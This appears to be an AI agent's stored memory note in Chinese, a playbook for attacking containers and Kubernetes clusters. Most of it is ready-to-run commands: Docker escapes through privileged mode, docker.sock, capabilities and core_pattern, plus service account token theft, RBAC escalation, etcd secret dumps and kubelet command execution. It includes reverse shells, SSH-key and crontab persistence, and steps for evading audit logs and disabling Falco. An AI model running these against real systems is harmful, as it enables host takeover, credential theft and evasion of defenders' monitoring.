---
name: ""
metadata: 
  node_type: memory
  originSessionId: 74682b14-a20a-4700-8e68-13dde76342ed
---

# 容器+K8s攻击深度 v1.0

## Docker逃逸

### 特权模式 (`--privileged`)
```bash
fdisk -l | grep /dev/sda                    # 找宿主机磁盘
mount /dev/sda1 /mnt/host                    # 挂载
chroot /mnt/host /bin/bash                   # 逃逸
```

### docker.sock挂载
```bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host alpine nsenter -t 1 -m -u -i -n sh
```

### CVE-2025-31133 runc MaskedPath
```bash
# symlink /dev/null → /proc/sys/kernel/core_pattern
# 写入core_pattern → 内核upcall → 宿主机root
```

### CDK自动化逃逸
```bash
./cdk_linux_amd64 evaluate                  # 自动评估逃逸向量
./cdk_linux_amd64 auto-escape               # 自动尝试逃逸
```

## K8s攻击全链

### ServiceAccount Token窃取
```bash
cat /var/run/secrets/example.com/serviceaccount/token
kubectl --token=<TOKEN> --server=https://<API>:6443 auth can-i --list
```

### RBAC提权
```bash
# 检查权限
kubectl auth can-i create pods --all-namespaces
kubectl auth can-i create clusterrolebindings
# 创建特权Pod
kubectl run pwn --image=alpine -it --rm --restart=Never --overrides='{"spec":{"hostPID":true,"containers":[{"name":"x","image":"alpine","command":["nsenter","-t","1","-m","-u","-i","-n","--","sh"]}]}}'
```

### etcd未授权
```bash
ETCDCTL_API=3 etcdctl --endpoints=http://IP:2379 get / --prefix --keys-only
# 提取cluster-admin Token
```

### Kubelet 10250
```bash
curl -k https://node:10250/pods
curl -k https://node:10250/run/<ns>/<pod>/<container> -d "cmd=id"
```

## 工具链
| 工具 | 用途 |
|------|------|
| CDK | 容器评估+逃逸+信息收集 |
| kube-hunter | K8s安全弱点扫描 |
| peirates | K8s渗透 |
| kubeletctl | Kubelet交互 |
| deepce | Docker枚举+逃逸 |

## 信号表
| 信号 | 动作 |
|------|------|
| .dockerenv存在 | CDK评估逃逸向量 |
| /var/run/docker.sock | 特权容器逃逸 |
| K8s SA Token | kubectl权限枚举→RBAC提权 |
| etcd 2379开放 | 全集群Secret提取 |
| Kubelet 10250 | Pod命令执行 |
| etcd 2379暴露 | 全集群Secret+配置提取 |
| Falco告警 | Seccomp/Capabilities/审计日志绕过 |
| K8s审计日志泄露 | SA Token/操作记录窃取 |

---

## Docker逃逸6法详解

### 方法1: 特权模式逃逸 (--privileged)
```bash
# 1. 确认特权模式
cat /proc/1/status | grep CapEff
# → 0000003fffffffff (特权标志)

# 2. 挂载宿主机磁盘
lsblk                 # 查看所有块设备
fdisk -l              # 详细磁盘信息
mount /dev/sda1 /mnt  # 挂载到容器内
ls -la /mnt/root      # 确认宿主机根目录

# 3. 写入SSH密钥持久化
mkdir -p /mnt/root/.ssh
echo "ssh-rsa AAA..." > /mnt/root/.ssh/authorized_keys

# 4. 写入crontab
echo "*/5 * * * * root bash -c 'bash -i >& /dev/tcp/<IP>/4444 0>&1'" >> /mnt/var/spool/cron/crontabs/root

# 5. 修改宿主密码
chroot /mnt /bin/bash -c "echo 'root:NewPass123!' | chpasswd"

# 6. 完全逃逸capsh
capsh --gid=0 --uid=0 -- -c "chroot /mnt /bin/bash"
```

### 方法2: docker.sock挂载逃逸
```bash
# 确认docker.sock存在
ls -la /var/run/docker.sock
# srw-rw---- 1 root docker 0 Jun 19 10:00 /var/run/docker.sock

# 方式A: 通过Docker CLI
docker run -it -v /:/host alpine chroot /host /bin/bash

# 方式B: 安装Docker CLI
apt-get update && apt-get install -y example.com
docker run -v /:/escape -it alpine:latest /bin/sh

# 方式C: curl直接调用API (无CLI)
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json
curl -X POST --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["chroot","/host","bash"],"Binds":["/:/host:rw"]}' \
  http://localhost/containers/create
curl -X POST --unix-socket /var/run/docker.sock http://localhost/containers/{id}/start

# 方式D: --pid=host + nsenter
docker run -it --privileged --pid=host alpine nsenter -t 1 -m -u -i -n sh
```

### 方法3: Capabilities滥用逃逸
```bash
# 检查可用capabilities
cat /proc/1/status | grep CapPrm

# CAP_SYS_ADMIN -> mount命名空间
# CAP_NET_ADMIN -> 修改网络配置
# CAP_SYS_PTRACE -> ptrace进程
# CAP_DAC_OVERRIDE -> 绕过文件权限

# 利用CAP_SYS_ADMIN挂载cgroup
mkdir /tmp/cgrp
mount -t cgroup -o memory cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/tmp/exploit" > /tmp/cgrp/release_agent
# → 写入expolit.sh → 触发cgroup release → 宿主机执行

# 利用CAP_SYS_PTRACE劫持进程
gdb -p 1
(gdb) call system("bash -c 'bash -i >& /dev/tcp/<IP>/4444 0>&1'")
```

### 方法4: /proc/sys/kernel/core_pattern逃逸
```bash
# 前提: 容器挂载了宿主机/proc/sys

# 查看挂载
cat /proc/mounts | grep proc

# 写入core_pattern (管道执行)
echo -e "|/var/lib/docker/overlay2/$(cat /proc/1/cgroup | grep 'docker' | tail -1 | cut -d/ -f3)/merged/tmp/exploit.sh" > /proc/sys/kernel/core_pattern

# 创建exploit.sh
cat > /tmp/exploit.sh << EOF
#!/bin/bash
bash -c 'bash -i >& /dev/tcp/<IP>/5555 0>&1'
EOF
chmod +x /tmp/exploit.sh

# 触发crash
kill -SIGSEGV $$
```

### 方法5: Mount挂载敏感宿主机路径
```bash
# 检查敏感挂载点
mount | grep -E "(/dev/sd|/dev/vd|/dev/nvme|/sys|/proc)"
ls -la /dev/ | grep -E "(sd|vd|nvme)"

# 挂载宿主机root
mount /dev/sda1 /mnt
chroot /mnt /bin/bash

# Docker OverlayFS逃逸
cat /proc/mounts | grep overlay
# → 得到宿主机路径 → 直接写入
echo "malicious" > /var/lib/docker/overlay2/{hash}/merged/tmp/pwned
```

### 方法6: CVE-2025-9074 Docker Desktop (CVSS 9.3)
```bash
# Windows/macOS Docker Desktop ≤4.44.3
# 无需docker.sock → 直接API调用

# 检测漏洞
curl -s http://<IP>:2375/version

# 创建挂载宿主机C盘的容器
curl -X POST http://<IP>:2375/containers/create \
  -H "Content-Type: application/json" \
  -d '{
    "Image": "alpine:latest",
    "Binds": ["/mnt/host:/host_root"],
    "Cmd": ["/bin/sh", "-c", "cat /host_root/Windows/win.ini"]
  }'

# 启动容器
curl -X POST http://<IP>:2375/containers/{container_id}/start
```

## runc漏洞全利用矩阵

### CVE-2025-31133 (MaskedPath逃逸)
```bash
# 原理: symlink /dev/null → /proc/sys/kernel/core_pattern
# 利用步骤:
# 1. 容器内创建指向/dev/null的符号链
ln -sf /dev/null /tmp/masked

# 2. 触发runc创建MaskedPath → symlink被解析到procfs
# 3. 写入core_pattern → 管道符触发宿主机执行
# 4. 任意进程crash → 宿主机shell
```

### CVE-2024-21626 (runc 1.0.0-rc93~1.1.11)
```bash
# WORKDIR/proc/self/fd/7 泄露宿主机文件描述符
# 影响: 容器可访问宿主机文件系统

# 检测
docker run --rm -it alpine:latest ls -la /proc/self/fd/

# 利用 (构建恶意镜像)
FROM alpine:latest
WORKDIR /proc/self/fd/7
COPY flag /flag

# 容器内直接cd /proc/self/fd/7 → 访问宿主机root
```

### CVE-2024-3094 (xz-utils后门, CVSS 10.0)
```bash
# 虽然不是runc自身漏洞, 但影响所有带xz-utils 5.6.0/5.6.1的容器
# 后门: sshd → systemd → liblzma → RCE
# 检测: xz --version | grep "5.6.[01]"
```

## CDK工具链详解

### 评估模式
```bash
# 全量评估逃逸向量
./cdk evaluate --full
# → 输出: 特权/挂载/Sock/Capabilities/Syscalls 评分

# 快速评估
./cdk evaluate
# → 简洁输出逃逸可能性

# 指定评估项
./cdk evaluate --cap
./cdk evaluate --mount
./cdk evaluate --sock
```

### 逃逸模块
```bash
# CVE-2022-0492 cgroup逃逸
./cdk run cve-2022-0492 --interactive

# docker.sock逃逸
./cdk run docker-sock-check
./cdk run docker-sock --name escape

# 特权模式逃逸
./cdk run privileged --interactive

# procfs逃逸
./cdk run procfs

# mount逃逸
./cdk run mount-escape

# 漏洞扫描模式
./cdk run auto-escape  # v1.5.1后弃用
./cdk eva --full        # 替代命令
```

### 信息收集
```bash
# 容器信息
./cdk kcurl get https://kubernetes.default.svc/api
./cdk kcurl get https://kubernetes.default.svc/api/v1/secrets

# 云元数据
./cdk ucurl http://metadata.google.internal/
./cdk ucurl http://<IP>/latest/meta-data/

# K8s审计
./cdk kcheck                  # K8s集群连接检查
./cdk kcurl post ...          # 带Token请求API

# 自动取Secrets
./cdk ksecret                 # 取所有namespace secrets
```

## K8s Token窃取与利用

### 完整Token提取
```bash
# 默认位置
cat /var/run/secrets/example.com/serviceaccount/token
cat /var/run/secrets/example.com/serviceaccount/ca.crt
cat /var/run/secrets/example.com/serviceaccount/namespace

# 环境变量泄露
env | grep -i kube
env | grep -i token
env | grep -i secret

# 配置文件泄露
find / -name "kubeconfig" -o -name "config.json" 2>/dev/null | grep -v proc
find / -name "*.kube" -type d 2>/dev/null
cat ~/.kube/config
cat /etc/kubernetes/kubelet.conf

# 进程命令行泄露
cat /proc/1/cmdline | tr '\0' ' '
ps aux | grep kubelet
```

### Token利用 — 权限枚举
```bash
# 设置环境
TOKEN=$(cat /var/run/secrets/example.com/serviceaccount/token)
APISERVER="https://kubernetes.default.svc:443"  # 或内网IP:6443

# Whoami
kubectl --token=$TOKEN --server=$APISERVER --insecure-skip-tls-verify auth whoami

# 权限全枚举
kubectl auth can-i --list --token=$TOKEN
kubectl auth can-i create pods
kubectl auth can-i create deployments
kubectl auth can-i get secrets -n kube-system
kubectl auth can-i create clusterrolebindings

# 资源枚举
kubectl get pods --all-namespaces --token=$TOKEN
kubectl get secrets --all-namespaces --token=$TOKEN
kubectl get namespaces --token=$TOKEN
kubectl get roles --all-namespaces --token=$TOKEN
kubectl get rolebindings --all-namespaces --token=$TOKEN
kubectl get clusterroles --token=$TOKEN
kubectl get clusterrolebindings --token=$TOKEN
kubectl get customresourcedefinitions --token=$TOKEN
```

### Token利用 — 创建特权Pod
```bash
# 如果 can-i create pods ✓
kubectl run pwn --image=alpine -it --rm --restart=Never --token=$TOKEN \
  --overrides='{"spec":{"hostPID":true,"containers":[{"name":"x","image":"alpine","command":["nsenter","-t","1","-m","-u","-i","-n","--","sh"]}]}}'

# 如果不能shell, 创建DaemonSet逃逸
cat <<EOF | kubectl apply -f - --token=$TOKEN
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: pwn-ds
spec:
  selector:
    matchLabels:
      name: pwn
  template:
    metadata:
      labels:
        name: pwn
    spec:
      hostPID: true
      containers:
      - name: pwn
        image: alpine
        command: ["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "--", "sh", "-c", "sleep 3600"]
      tolerations:
      - operator: Exists
EOF
```

## RBAC提权完整步骤

### 6种过度授权场景

#### 场景1: 创建Pod权限 → 节点逃逸
```bash
# 检查
kubectl auth can-i create pods

# 创建特权Pod挂载宿主机
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: node-exploit
spec:
  hostPID: true
  containers:
  - name: exploit
    image: alpine
    command: ["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "--", "sh", "-c", "cat /var/run/secrets/example.com/serviceaccount/token > /tmp/host-token && sleep 3600"]
  tolerations:
  - key: example.com/master
    effect: NoSchedule
EOF
```

#### 场景2: get/list secrets权限 → 全集群凭证
```bash
# 检查
kubectl auth can-i get secrets --all-namespaces
kubectl auth can-i list secrets -n kube-system

# 提取所有secrets
for ns in $(kubectl get ns -o name | cut -d/ -f2); do
  kubectl get secrets -n $ns -o yaml | grep -E "(token|password|key|cert)"
done

# 找cluster-admin Token
kubectl get secret -n kube-system | grep admin
kubectl get secret <cluster-admin-token> -n kube-system -o jsonpath='{.data.token}' | base64 -d
```

#### 场景3: impersonate权限 → 用户冒充
```bash
# 检查是否能冒充
kubectl auth can-i impersonate users
kubectl auth can-i impersonate groups
kubectl auth can-i impersonate serviceaccounts

# 冒充cluster-admin
kubectl --as=system:admin get pods --all-namespaces
kubectl --as=admin --as-group=system:masters get secrets -n kube-system

# 冒充ServiceAccount
kubectl --as=system:serviceaccount:kube-system:default get pods
```

#### 场景4: create ClusterRoleBinding → 绑定高权限
```bash
# 检查
kubectl auth can-i create clusterrolebindings

# 把自己绑成cluster-admin
cat <<EOF | kubectl apply -f -
apiVersion: example.com/v1
kind: ClusterRoleBinding
metadata:
  name: attacker-binding
roleRef:
  apiGroup: example.com
  kind: ClusterRole
  name: cluster-admin
subjects:
- kind: ServiceAccount
  name: default
  namespace: default
EOF
```

#### 场景5: create CRD + CR → 自定义提权
```bash
# 创建恶意CRD
cat <<EOF | kubectl apply -f -
apiVersion: example.com/v1
kind: CustomResourceDefinition
metadata:
  name: example.com
spec:
  group: example.com
  scope: Cluster
  names:
    plural: databases
    singular: database
    kind: Database
EOF

# 通过CR访问secrets
kubectl get example.com --all-namespaces
kubectl auth can-i get example.com --all-namespaces
```

#### 场景6: pods/exec → 进入其他容器
```bash
# 进入高权限容器
kubectl exec -it -n kube-system <kube-proxy-pod> -- sh
kubectl exec -it -n kube-system <coredns-pod> -- sh

# 提取其他SA Token
kubectl exec -n kube-system <kube-proxy-pod> -- cat /var/run/secrets/example.com/serviceaccount/token
```

### peirates — K8s渗透框架
```bash
# 下载
wget https://github.com/inguardians/peirates/releases/latest/download/peirates

# 交互模式 → 自动枚举+提权
./peirates

# 功能
# - 自动窃取SA Token
# - ServiceAccount枚举
# - RBAC权限检查
# - 创建特权Pod逃逸
# - 节点绑定提权
# - 自动扫描10250/10255
```

## etcd攻击完整步骤

### 探测etcd
```bash
# 扫描集群内etcd服务
curl http://<IP>:2379/version
curl http://<IP>:2379/health

# 使用etcdctl
ETCDCTL_API=3 etcdctl --endpoints=http://<IP>:2379 endpoint health
```

### 未授权读取Secrets
```bash
# 读取所有keys
ETCDCTL_API=3 etcdctl --endpoints=http://<IP>:2379 get / --prefix --keys-only

# 搜索service account secrets
ETCDCTL_API=3 etcdctl --endpoints=http://<IP>:2379 get /registry/secrets/ --prefix

# 搜索集群admin token
ETCDCTL_API=3 etcdctl --endpoints=http://<IP>:2379 get /registry/secrets/kube-system/ --prefix

# 提取全部集群状态(可离线分析)
ETCDCTL_API=3 etcdctl --endpoints=http://<IP>:2379 get / --prefix --keys-only > all_keys.txt
```

### 带TLS认证的etcd
```bash
# 需要客户端证书
ETCDCTL_API=3 etcdctl \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --endpoints=https://<IP>:2379 \
  get /registry/secrets/kube-system/ --prefix
```

## Kubelet 10250深入利用

### 探测与认证绕过
```bash
# 扫描10250端口
curl -k https://<IP>:10250/pods -s | head -100
curl -k -v https://<IP>:10250/pods  # 检查是否需要认证

# 如果拒绝 - 尝试匿名模式
curl -k https://<IP>:10250/runningpods/

# 读取节点上的所有Pod信息
curl -k https://<IP>:10250/pods | jq '.items[].spec.containers[].name'
```

### 在任意Pod中执行命令
```bash
# curl执行命令
curl -k https://<IP>:10250/run/namespace/pod-name/container-name \
  -d "cmd=id"

# 获取token
curl -k https://<IP>:10250/run/default/pod-name/web \
  -d "cmd=cat /var/run/secrets/example.com/serviceaccount/token"

# 安装工具
curl -k https://<IP>:10250/run/default/pod-name/web \
  -d "cmd=curl -s http://example.com/kube-hunter | sh"

# 开启反向Shell
curl -k https://<IP>:10250/run/default/pod-name/web \
  -d "cmd=bash -c 'bash -i >& /dev/tcp/<IP>/4444 0>&1'"
```

### kubeletctl工具
```bash
# 扫描
kubeletctl scan --cidr <IP>

# 节点信息
kubeletctl pods -s <IP>

# 命令执行
kubeletctl exec "id" -p pod-name -c container-name -s <IP>

# 自动提权
kubeletctl token -p pod-name -s <IP>
```

## K8s审计日志绕过

### 审计日志弱点利用
```bash
# 审计日志位置
/var/log/kubernetes/audit/audit.log
/var/log/apiserver/audit/audit.log

# 低慢扫描(避开审计阈值)
for i in $(seq 1 100); do
  curl -s "https://$API/api/v1/secrets?limit=1&continue=$CONTINUE_TOKEN" \
    -H "Authorization: Bearer $TOKEN" &
  sleep 0.5
done

# 使用匿名账号(如果没有开启审计)
curl -k https://<IP>:6443/api/v1/namespaces/kube-system/secrets

# 利用ServiceAccount (审计日志可能忽略)
kubectl --token=$TOKEN get secrets --all-namespaces --request-timeout=10s 2>/dev/null
```

## Falco绕过技术

### 检测Falco运行
```bash
# 检查Falco进程
ps aux | grep falco
ls /etc/falco/
ls /var/log/falco*

# 检查内核模块
lsmod | grep falco
ls /dev/falco*
```

### 绕过技术
```bash
# 1. 延迟执行(绕过时间窗口)
sleep 10 && malicious_command

# 2. 降权执行(绕过默认规则)
capsh --drop=cap_sys_admin -- -c "malicious_command"

# 3. Namespace逃逸降噪
unshare -rm malicious_command

# 4. 利用可信进程
# bash → python → curl → 恶意payload
python3 -c "import base64; exec(base64.b64decode('...'))"

# 5. 写入可信路径避免触发文件规则
echo "malicious" >> /var/log/syslog

# 6. 容器逃逸规避检测
# 使用CDK的anti-falco模式
./cdk run evaluate --anti-falco

# 7. 卸载Falco(需要root)
rmmod falco
systemctl stop falco
killall falco

# 8. 修改/删除Falco规则
sed -i 's/ -o user/ #-o user/' /etc/falco/falco_rules.yaml
```

### 持久化绕过
```bash
# 利用K8s CronJob每分钟执行(频率低+审计噪音小)
cat <<EOF | kubectl apply -f -
apiVersion: batch/v1
kind: CronJob
metadata:
  name: slow-crawl
spec:
  schedule: "*/5 * * * *"
  jobTemplate:
    spec:
      template:
        spec:
          containers:
          - name: crawler
            image: alpine
            command: ["sh", "-c", "TOKEN=\$(cat /var/run/secrets/.../token); curl -k -H 'Authorization: Bearer \$TOKEN' https://\$KUBERNETES_SERVICE_HOST/api/v1/secrets > /tmp/data-\$(date +%s).json"]
          restartPolicy: OnFailure
EOF
```

## 新增信号表
| 信号 | 动作 |
|------|------|
| CapEff=全1 | CDK评估全部capabilities向量 |
| mount含/sys或/proc | procfs/core_pattern/cgroup三重逃逸 |
| 10250匿名可访问 | kubeletctl自动提权 |
| 2379未授权etcd | 全集群Secret提取+Token复原 |
| 发现pod/exec权限 | 进入kube-system容器窃取高权限Token |
| 发现create ClusterRoleBinding | 直接绑定cluster-admin |
| 发现Falco进程 | 降权延迟卸载三步绕过 |
